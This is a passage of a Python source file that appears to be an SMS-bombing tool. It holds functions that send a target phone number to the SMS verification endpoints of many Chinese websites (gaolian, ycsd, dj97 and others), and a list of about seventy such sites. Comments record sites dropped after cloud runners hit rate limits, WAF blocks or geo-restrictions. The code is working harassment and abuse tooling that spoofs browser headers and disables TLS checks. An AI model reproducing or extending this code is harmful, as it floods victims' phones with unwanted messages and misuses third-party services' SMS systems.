                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'1lipin失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----1lipin{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'1lipin：发送失败 {str(j)[:120]}')
    return None


def gaolian(tab, browser, phone, dry_run=True):
    """gaolian（www.gaolianonline.com）短信接口（2026-12-27 实测）

    方向2 B线：该站 JS 的真实模板 —— GET https://api.gaolian.com/api/sms/send?phoneNumber=
    本地双测：随机号 → {"msg":"发送验证码成功...","code":200}；12345 → {"msg":"手机号为空或不正确...","code":500}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://api.gaolian.com/api/sms/send"
    headers = {"User-Agent": ua, "Referer": "https://www.gaolianonline.com/",
               "Origin": "https://www.gaolianonline.com"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.gaolianonline.com/', timeout=(8, 20), verify=False)
            logger.info(f'gaolian dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'gaolian dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={"phoneNumber": phone}, headers=headers,
                     timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'gaolian失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----gaolian{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'gaolian：发送失败 {str(j)[:120]}')
    return None


def ycsd(tab, browser, phone, dry_run=True):
    """ycsd（www.ycsd.cn）短信接口（2026-12-27 实测）

    方向2 B线：该站 JS 的真实模板 —— POST https://pubapi.ycsd.cn/api/auth/sendSms
    form {phone, type:"login"}。
    本地双测：随机号 → {"code":0,"data":{"success":1}}；12345 → {"code":10034,"msg":"请输入正确的手机号"}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://pubapi.ycsd.cn/api/auth/sendSms"
    headers = {"User-Agent": ua, "Referer": "https://www.ycsd.cn/",
               "Origin": "https://www.ycsd.cn", "X-Requested-With": "XMLHttpRequest",
               "Content-Type": "application/x-www-form-urlencoded"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.ycsd.cn/', timeout=(8, 20), verify=False)
            logger.info(f'ycsd dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'ycsd dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={"phone": phone, "type": "login"}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'ycsd失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----ycsd{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '0' and j.get('data', {}).get('success') == 1
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'ycsd：发送失败 {str(j)[:120]}')
    return None


def dj97(tab, browser, phone, dry_run=True):
    """dj97（www.dj97.com）短信接口（2026-12-27 实测）

    方向2 B线：该站 JS 的真实模板 —— POST /index/sms/sendNew form {mobile}。
    本地双测：随机号 → {"result":"succeed","errors":"ok"}；12345 → {"result":"failed","errors":"手机号错误！"}。
    """
    import requests

    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"
    url = "https://www.dj97.com/index/sms/sendNew"
    headers = {"User-Agent": ua, "Referer": "https://www.dj97.com/",
               "X-Requested-With": "XMLHttpRequest",
               "Content-Type": "application/x-www-form-urlencoded"}
    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.dj97.com/', timeout=(8, 20), verify=False)
            logger.info(f'dj97 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'dj97 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={"mobile": phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'dj97失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----dj97{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and j.get('result') == 'succeed'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'dj97：发送失败 {str(j)[:120]}')
    return None


FUNCTIONS = [zzycn, tmsbuk, wangxinyun, jd100, winechun, bingchuan, guaguaiot, badianyike, game9377, matefix, unipus, qijulive, huace, xiezuocat, sdbao, mysmp, sdyts, dingdong, niuxuezhang, igetcool, airdoc, uqbike, top8341, zaiguahao, lvcchong, jswxjy, fanzhi, yunlizhi, csice, baicaidi, saechina, ddwj, tiangong, lddgo, sfexpress, shifou, mpsj, lsym, ip31061, tengyueda, jixiang, hanvon, aww5, ip124, qlbeoka, chexiang, lawhelp, jiuchao, yuanjiao, ufans, kelas, oqishang, kailuo, gxeszx, dmhr, kf53, beisen, etavisa, japma, xjy, fy10, dingj, huaguard, fmill, qlims, c87, crd, mornsun, lipin, gaolian, ycsd, dj97]  # fire114 已下线：云端 2 次失败，返回 "请2分钟后刷新页面或直接联系管理员操作"（本地双测通过）  # blackview4g 已下线：Actions 云端 code=429 请求过于频繁 ×2（cf-probe 同 429），本地直连 200 success  # yeshi 已下线：Actions 云端 ConnectTimeout（api.yeshi.me）×2，本地/新加坡代理 200 success=true  # gzygxy 已下线：Actions 云端 errorCode=1005036 访问异常被拦截 ×2，本地/新加坡代理 200 成功  # etcjz 已下线：Actions 云端 ConnectTimeout（qtzl.etcjz.cn）×2，本地/新加坡代理 200 code=0 发送成功  # scjt 已下线：Actions 云端返回 HTML（WAF） ×2，本地/新加坡代理 200 code=2000 发送成功  # youton 已下线：Actions 云端 DNS NameResolutionError（pay.youtonwangluo.cn 解析失败）×2  # job5156 已下线：Actions 云端返回 HTML（本地/新加坡代理 200 发送短信验证码成功），云跑不通  # apex4u 已下线：国外站（孟加拉 Apex Footwear，api.apex4u.com），用户 12-26 要求移除  # gsxetc 已下线：Actions 云端 ConnectionError RemoteDisconnected ×2（本地/新加坡代理 200 发送成功），云跑不通  # gexing 已下线：Actions 云端 ConnectTimeout（gxsjl.ge-xing.cn:32004）×2，本地/新加坡代理 200 可发码  # weiyu 已下线：云端首次 code=400 请先输入手机号（json 误发），改 data 表单后云端返回 System Error HTML 页；本地/新加坡代理 200 成功，云跑不通  # eyes 已下线：Actions 云端 code=20069「请更换网络环境」×2（本地/新加坡代理 200 可发码），海外 IP 不可达  # supor 已下线：Actions 云端返回 code=500「似乎有点小问题」（本地/新加坡代理 200 成功），云跑不通  # qibing 已下线：Actions 云端 code=1050「平台暂不对海外用户提供服务」（本地/新加坡代理 200 可发码，海外 IP 不可达）  # chint 已下线：Actions 云端 ConnectTimeout（taichi.chint.com:6443 端口），本地/新加坡代理 200 可发码  # weimob 复测仍 data.rs=2（云端）  # m95303 已下线：Actions 云端 ReadTimeout（本地/新加坡代理 200 可发码），云跑不通  # xz110 已下线：Actions 云端 ReadTimeout（25s/45s 均超时；本地/新加坡代理 200 可发码），云跑不通  # weimob 已下线：Actions 云端 data.rs=2（本地/新加坡代理 rs=1 成功、12345 rs=0），云跑不通  # pwma 已下线：Actions 云端 ConnectionError RemoteDisconnected（本地/新加坡代理 200 可发码，加 Chrome UA 重试仍断），云跑不通  # ddzuwu 已下线：Actions 云端返回 status=success code=201「请求环境不安全，禁止访问」（本地/新加坡代理 200 可发码），云跑不通  # chetuoche 已下线：Actions 云端返回 /_guard/html.js 人机校验页（本地/新加坡代理 200 可发码），云跑不通  # hellobike 已下线：Actions 云端返回 code=150 访问受限（本地/新加坡代理 200 可发码），云跑不通  # m120 已下线：Actions 云端空响应（本地/新加坡代理 200 可发码），云跑不通  # fesco 已下线：Actions 云端返回 source 参数为 null 的 500（本地/新加坡代理 200 可发码），云跑不通  # miaozo 已下线：Actions 云端返回 SMS_NAME_REQUIRE（本地/新加坡代理 200 可发码），云跑不通  # homedoctor 已下线：Actions 云端返回 HTML 拦截页（本地/新加坡代理 200 可发码），云跑不通  # wandao 已下线：Actions 云端 API 返回 403 Forbidden WAF（本地/新加坡代理 200 可发码；带 Referer/Origin 重试仍 403），云跑不通  # btbzwap 已下线：Actions 云端 ConnectTimeout（8092 端口连不上；本地/新加坡代理 200 可发码），云跑不通  # rsks 已下线：Actions 云端返回 WAF HTML 页（本地 state=200 发送成功，云端被 WAF 拦），云跑不通  # sichuanair 已下线：Actions 云端回 E-02-03-002 please send sms later（IP 频控）  # shippingchina 已下线：GitHub runner 连它 ConnectTimeout（本地/新加坡代理/check-host 都 200）；dzsc 已下线：dzsc.com 在 GitHub runner（海外 IP）持续 ConnectTimeout，云端跑不通，函数代码保留
